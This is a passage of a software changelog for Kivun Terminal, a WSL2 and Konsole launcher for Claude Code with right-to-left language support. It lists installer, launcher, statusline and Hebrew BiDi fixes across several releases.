- **Statusline** (`payload/statusline.mjs`, `payload/configure-statusline.js`) - 2-line ANSI-coloured status bar shown at the bottom of Claude Code's TUI. Line 1: folder, model (green for Opus, yellow for Sonnet/Haiku), context-usage bar, total tokens, session duration, cwd. Line 2: `Session -- undefined -- | Weekly -- undefined --` placeholders (Claude Code 2.1.71 doesn't expose rate-limit data to statusline stdin; byte-for-byte matching the reference project's output).
- **23-language prompt table** (`payload/kivun-terminal.bat` `:SET_LANG_PROMPT`) - expanded from the old 2-branch (English/Hebrew) to the full 23-language set: english, hebrew, arabic, persian, urdu, kurdish, pashto, sindhi, yiddish, syriac, dhivehi, nko, adlam, mandaic, samaritan, dari, uyghur, balochi, kashmiri, shahmukhi, azeri-south, jawi, turoyo.
- **Folder picker on launch** (`payload/folder-picker.wsf`) - optional via `FOLDER_PICKER=true` in `config.txt`. Native Windows folder-browse dialog pops before Konsole opens. Right-click "Open with Kivun Terminal" context-menu entries bypass it.
- **`fonts-noto-color-emoji`** added to installer step `[4/7]` so emojis (`👋`, `🔧`, `💻`, etc.) render as colour glyphs in Konsole instead of tofu boxes.
- **`VCXSRV X SERVER`** default flipped to `USE_VCXSRV=true` in `config.txt` - VcXsrv is the reliable path for Alt+Shift keyboard switching; launcher still falls back cleanly to WSLg if VcXsrv isn't installed or reachable.
- **Save-defaults on reinstall** - NSIS now wraps the `config.txt` `File` directive in `${IfNot} ${FileExists}` so existing user edits survive reinstall.

#### Statusline & settings plumbing (WSL-specific)

- **Statusline registration** (`payload/kivun-launch.sh`) - idempotent on every launch: copies `statusline.mjs` into `~/.local/share/kivun-terminal/`, fixes line endings, writes a dedicated `~/.local/share/kivun-terminal/settings.json` with just `{statusLine.type, statusLine.command}`, and also updates `~/.claude/settings.json` via `configure-statusline.js`.
- **`--settings` flag** - the tmp Claude-launch script invokes `claude --settings "$KT_SETTINGS" --append-system-prompt "..."`. Necessary because when cwd is under `/mnt/c/Users/<user>/`, Claude walks up the directory tree and picks up `%USERPROFILE%/.claude/settings.json`, which has a Windows-path `statusLine.command` (`node "C:/..."`) that Linux `node` cannot execute - silently breaking the user-home registration. The `--settings` override guarantees the Linux-path statusline wins.
- **Only-install-Node-if-missing** - NSIS step `[5/7]` now runs `command -v node >/dev/null` before `apt-get install nodejs npm`. When Claude's installer script has already placed a non-apt Node (common when Claude Code was installed prior to our installer), apt would otherwise fail with `exit 100 - held broken packages`.
- **`x11-xserver-utils` added to step `[4/7]`** so `xrandr` is available for primary-monitor detection (falls back to Xinerama head-at-0,0 when `xrandr` doesn't expose a `connected primary` tag).

#### Konsole positioning & window management

- **Primary-monitor-only window** (no longer spans both screens on dual-monitor setups). `payload/kivun-terminal.bat` queries Windows via `wmic DESKTOPMONITOR` (PowerShell is blocked by Group Policy on some machines - wmic works where PS doesn't). Passes `X Y W H` as a 7th argument to `kivun-launch.sh`.
- **80% of primary-monitor, centered** - users wanted a windowed-but-roomy default instead of maximized. Computed as `(TARGET_W*80/100, TARGET_H*80/100)`, positioned at the centre of the primary monitor.
- **Shortcut + WSL bash subprocess launch minimized** - `SW_SHOWMINIMIZED` on the desktop/Start Menu shortcut, `start "Kivun Bash" /MIN` on the WSL bash child. No visible CMD windows cluttering the desktop; all output still in `LAUNCH_LOG.txt` / `BASH_LAUNCH_LOG.txt`.
- **No `pause` on success paths** - the bat exits cleanly once Konsole is confirmed running (minimized window would otherwise need user to click it to dismiss).

#### Hebrew RTL - known upstream limitation documented

- **Upstream issue filed & consolidated** - [anthropics/claude-code#39881](https://github.com/anthropics/claude-code/issues/39881) tracks this. Detailed BiDi analysis + Option-A (RLM-prefix) fix proposal posted as a comment: [#39881 (comment)](https://github.com/anthropics/claude-code/issues/39881#issuecomment-4281323284). Full internal analysis kept at `docs/FEATURE_REQUEST_ANTHROPIC.md`; trimmed public version at `docs/FEATURE_REQUEST_ANTHROPIC_ISSUE.md`.
- **Prompt hack reverted** - earlier attempts to instruct Claude via `--append-system-prompt` to start replies with a dash / header / blank line all failed (Claude ignored formatting constraints on roughly half of replies). `RLM_SUFFIX` is now empty; the system prompt is minimal (`"Always respond in <Language>"` only), matching the reference project. Saves tokens and avoids brittle failing instructions.
- **TROUBLESHOOTING.md** - new section "Claude's Hebrew/Arabic response is left-aligned on the first line" explaining the upstream nature of the issue, what does and doesn't work, and a link to #39881 so users can 👍 it.

### Post-release patches - 2026-04-19 (same-day)

Patches applied to the 1.0.6 payload (version string unchanged; rebuilt `Kivun_Terminal_Setup.exe`).

#### Installer (`installer/Kivun_Terminal_Setup.nsi`)

- **WSL2 setup** - explicitly run `wsl --set-default-version 2` and `wsl --update` before installing Ubuntu; if Ubuntu exists on WSL1, convert it silently with `wsl --set-version Ubuntu 2`. Eliminates the `WSL1 is not supported with your current machine configuration` noise at the top of the install log.
- **Konsole install no longer hangs.** Root causes were (1) `sudo apt-get ...` waiting forever for a password with no TTY, and (2) NSIS `nsExec::ExecToLog` deadlocking on high-volume apt output (~300–500 MB of KDE dependencies). Now runs as `wsl -d Ubuntu -u root`, redirects output to `/tmp/kivun-apt.log`, and uses `nsExec::Exec` (no pipe capture). Install split into 6 numbered steps so Cancel is usable between them.
- **Every error path ends in an OK/Cancel MessageBox** - no more Task-Manager-to-kill-installer situations.
- **VcXsrv section default-checked** (`Section "VcXsrv..."` instead of `Section /o ...`) and **auto-skips** when VcXsrv is already installed. Check uses `$PROGRAMFILES64\VcXsrv\vcxsrv.exe` (NSIS is 32-bit, so plain `$PROGRAMFILES` is WOW64-redirected to `Program Files (x86)` - the wrong path) and falls back to `SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\VcXsrv is X server` in both 32- and 64-bit registry views.
- **Desktop shortcut now actually appears.** Two bugs: (a) `kivun_icon.ico` was referenced by the shortcut but never copied to `$INSTDIR` (added to `File` directives); (b) admin-elevated `$DESKTOP` / `$SMPROGRAMS` pointed at the elevated account's folders, not the invoking user's - added `SetShellVarContext current` in both install and uninstall sections.

#### Windows launcher (`payload/kivun-terminal.bat`)

- **Bat parsing fix.** Added `REM` and a nested `for ... call :STRIP_CR %%V` inside an `if exist config.txt (...)` block broke CMD's nested-parens parser and the script silently exited mid-run (no visible error, no CMD window, `LAUNCH_LOG.txt` just cut off). Reverted the config parser to the original simple form.
- **CR-tolerant language match.** Config lines come in as CRLF, so `%RESPONSE_LANGUAGE%` can end up as `english\r`. Comparison now uses `%RESPONSE_LANGUAGE:~0,6%` - first 6 chars, trailing CR harmless.
- **WSL path conversion for `$INSTDIR`.** `%~dp0` ends with `\`, which `wslpath` interprets as an escape. Now strips the trailing backslash before calling `wslpath -a`, and if that still fails, falls back to manual drive-letter conversion via the new `:WIN_TO_WSL_PATH` subroutine. Without this, the launch command was built with an empty `INST_WSL`, shifting every argument and passing an empty `CLAUDE_PROMPT` to `claude --append-system-prompt`.
- **Run as the WSLg-dir owner.** `wsl -d Ubuntu ...` now detects `stat -c %U /mnt/wslg/runtime-dir` and passes `--user <owner>`. See the TROUBLESHOOTING note on Qt runtime-dir checks for why this matters.
- **CRLF line endings enforced.** `kivun-terminal.bat` must be saved as CRLF. Files round-tripped through WSL/`cp` get LF-only endings, which CMD's parser silently mishandles in nested blocks.

#### WSL launcher (`payload/kivun-launch.sh`)

- **Hebrew RTL alignment.** Changed `BidiLineLTR` from `true` to `false` in the generated Konsole profile when `TEXT_DIR=rtl`. With `BidiLineLTR=true`, BiDi reordered the letters correctly but left the line base direction LTR (Hebrew showed left-aligned); with `false`, Konsole auto-detects line direction and Hebrew lines become RTL/right-aligned while English lines stay LTR.
- **`XDG_RUNTIME_DIR` no longer broken.** Previous logic replaced WSLg's `/mnt/wslg/runtime-dir` with a private `/tmp/runtime-<uid>` whenever `[ ! -O ]` returned true - which breaks Konsole's Wayland/D-Bus socket discovery because sockets live in the WSLg dir. Now tests `-d && -w && -S $WSLG_DIR/wayland-0` and keeps WSLg's dir when usable.
- **Qt permission check.** When we own `/mnt/wslg/runtime-dir` (i.e. we were launched as the right user), `chmod 700` on startup so Qt's `0700 only` check passes - without this, `QStandardPaths: wrong permissions ... 0777 instead of 0700` means no visible Konsole window.
- **Stale konsole cleanup.** `pkill -x -u $UID konsole` before launch - zombie Konsole processes from earlier failed runs were being picked up by `xdotool search --class konsole` as the "found Konsole window," making every retry appear to succeed while the new window never rendered.
- **Per-UID temp script path.** `/tmp/kivun-claude-launch-$(id -u).sh` instead of a fixed path. A stale file owned by a different UID (from an earlier run) would cause `Permission denied` on overwrite and make Konsole launch the old script's contents.
- **Better temp-script diagnostics.** Now prints the `claude` binary location, working dir, and exit code. If `claude` isn't in `PATH`, prints install instructions instead of silently closing.

#### Docs

- TROUBLESHOOTING.md - added sections for Qt runtime-dir checks, installer-appears-frozen, silent-bat-exit, and permission-denied on the temp script.


### Added - first standalone release

Kivun Terminal is carved out of the `chat/` folder in the ClaudeCode Launchpad CLI repo and published as its own product: a WSL2 + Ubuntu + Konsole launcher for Claude Code with real RTL/BiDi rendering that Windows Terminal cannot provide.

- **NSIS installer** (`Kivun_Terminal_Setup.exe`) - single-click installation of WSL2, Ubuntu, Konsole, wmctrl, xdotool, and the Claude Code CLI.
- **Dedicated install directory** `%LOCALAPPDATA%\Kivun-WSL` - separates logs, config, and launchers from Launchpad CLI v2.4.x (`%LOCALAPPDATA%\Kivun`), allowing both products to coexist on the same machine.
- **11 supported RTL languages** via `PRIMARY_LANGUAGE` in `config.txt`: hebrew, arabic, persian, urdu, pashto, kurdish, dari, uyghur, sindhi, azerbaijani (with Hebrew as default).
- **`KivunTerminal` Konsole profile** (renamed from `ClaudeHebrew` - the old name implied Hebrew-only). Deployed automatically on first launch.
- **`ColorSchemeNoam`** color scheme - light blue background (`#C8E6FF`) with dark foreground for readability.
- **VERSION file** drives the product version string in both the NSIS build and the batch launcher (single source of truth).
- **VcXsrv mode** (optional component) - enables real Alt+Shift keyboard layout switching inside Konsole. Falls back to WSLg when VcXsrv isn't available.
- **Right-click folder integration** (optional component) - "Open with Kivun Terminal" entry on Windows Explorer folder context menus.
- **Desktop + Start Menu shortcuts** - quick launch into `%USERPROFILE%`.
- **GitHub Actions release pipeline** (`build-windows.yml`) - tagging `v1.0.6` automatically builds `Kivun_Terminal_Setup.exe` and attaches it to the GitHub Release. RC and beta tags are marked pre-release.
- **Docs** - README, README_INSTALLATION, SECURITY, CREDENTIALS, TROUBLESHOOTING.

### Fixed - issues inherited from `chat/`

- `kivun-terminal.bat` referenced `%~dp0kivun.xlaunch`, which did not exist. `kivun.xlaunch` is now shipped in the payload.
- Launcher previously wrote logs to `%LOCALAPPDATA%\Kivun\` - the same directory Launchpad CLI uses. Changed to `%LOCALAPPDATA%\Kivun-WSL\` to prevent cross-contamination.
- Konsole profile name hardcoded as `ClaudeHebrew` despite 11 supported languages. Renamed to `KivunTerminal`.
- `config.txt` referenced three documentation files (`SECURITY.txt`, `CREDENTIALS.txt`, `README_INSTALLATION.md`) that never existed. All three are now written and shipped.

### Known limitations

- Installer is unsigned - Windows SmartScreen will show a warning on first run. Code signing requires a certificate (~$100/year) and is deferred.
- Konsole statusline (Sonnet/Opus badge, context %, session usage) - present in Launchpad CLI v2.4.x but not yet ported to this WSL variant. Planned for v1.1.
- macOS and native Linux builds are out of scope for v1.0.6. Planned for v1.1 (macOS via `pkgbuild` and GitHub Actions `macos-latest` runner).

[1.1.7]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.7
[1.1.6]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.6
[1.1.5]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.5
[1.1.4]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.4
[1.1.3]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.3
[1.1.2]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.2
[1.1.1]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.1
[1.1.0]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.1.0
[1.0.6]: https://github.com/noambrand/kivun-terminal-wsl/releases/tag/v1.0.6
